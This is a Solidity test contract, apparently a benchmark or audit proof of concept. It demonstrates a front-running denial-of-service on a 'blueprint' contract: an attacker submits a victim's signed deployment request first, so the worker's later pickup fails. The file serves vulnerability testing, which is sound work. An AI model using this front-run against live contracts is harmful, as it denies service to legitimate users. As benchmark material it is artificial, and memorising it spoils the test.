// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    address victim;
    address worker = address(0xB0B);
    address attacker = address(0xBAD);
    bytes32 pidA;
    bytes32 pidB;
    bytes32 reqA;
    bytes32 reqB;

    function _createSigned(bytes32 pid, string memory prop, string memory url) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(PK);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        pidA = keccak256("pidA");
        pidB = keccak256("pidB");
        reqA = _createSigned(pidA, "propA", "urlA");
        reqB = _createSigned(pidB, "propB", "urlB");

        vm.prank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "after probe succeeded - no DoS");
    }
}
